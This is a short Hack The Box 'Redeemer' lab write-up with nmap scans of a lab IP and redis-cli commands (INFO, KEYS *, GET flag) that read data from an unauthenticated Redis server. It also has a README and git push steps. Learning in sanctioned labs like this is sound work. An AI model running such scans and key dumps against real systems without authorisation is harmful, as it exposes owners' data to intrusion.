# Redeemer-HackTheBox Cybersecurity-learning-journey


I just solved Redeemer on Hack The Box! https://labs.hackthebox.com/achievement/ma chine/3398529/472  #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting

# Hack The Box - Redeemer Writeup Repository



---

# Root README.md

```markdown
# Hack The Box - Starting Point Writeups

This repository contains my personal walkthroughs for Hack The Box Starting Point machines.

## Completed Machines
- Fawn
- Dancing
- Redeemer

## Skills Practiced
- FTP enumeration
- SMB enumeration
- Redis exploitation
- Nmap scanning
- Anonymous access
- Service enumeration

## Disclaimer
These writeups are for educational purposes only.
```

---

# Redeemer/writeup.md

````markdown
# Redeemer - Hack The Box

## Target IP
10.129.169.225

---

## Enumeration
### Initial Scan
```bash
nmap -Pn -sC -sV 10.129.169.225
````

### Full Port Scan

```bash
sudo nmap -Pn -p- --min-rate 1000 10.129.169.225
```

### Findings

* Port 6379 open
* Redis 5.0.7

---

## Redis Enumeration

### Connect

```bash
redis-cli -h 10.129.169.225
```

### Server Info

```bash
INFO
```

---

## Find Keys

```bash
KEYS *
```

---

## Retrieve Flag

```bash
GET flag
```

---

## Lessons Learned

* Redis service discovery
* Full port scanning
* Redis CLI basics
* Key enumeration
* Anonymous database access
* Service exploitation

````

---

# GitHub Push Commands
```bash
git init
git add .
git commit -m "Added HTB Redeemer writeup"
git branch -M main
git remote add origin https://github.com/yourusername/htb-starting-point-writeups.git
git push -u origin main
````
 https://labs.hackthebox.com/achievement/ma
chine/3398529/472
 #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting
